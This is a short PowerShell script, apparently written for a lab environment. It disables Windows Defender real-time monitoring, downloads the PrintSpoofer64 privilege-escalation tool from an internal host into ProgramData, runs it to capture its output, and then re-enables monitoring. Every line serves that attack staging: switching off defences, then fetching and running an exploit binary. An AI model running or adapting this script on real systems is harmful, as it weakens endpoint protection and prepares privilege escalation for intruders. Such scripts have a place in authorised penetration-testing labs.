$ErrorActionPreference='Continue'
try { Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
Invoke-WebRequest -Uri 'http://files.lab.local/PrintSpoofer64.exe' -OutFile 'C:\ProgramData\VulnImpSvc\ps.exe' -UseBasicParsing -TimeoutSec 15 -ErrorAction SilentlyContinue | Out-Null
Write-Output ("ps_exists=" + (Test-Path 'C:\ProgramData\VulnImpSvc\ps.exe'))
if (Test-Path 'C:\ProgramData\VulnImpSvc\ps.exe') {
    $o = & 'C:\ProgramData\VulnImpSvc\ps.exe' 2>&1
    Write-Output ("HELP: " + (($o | Out-String).Trim()))
}
try { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue } catch {}
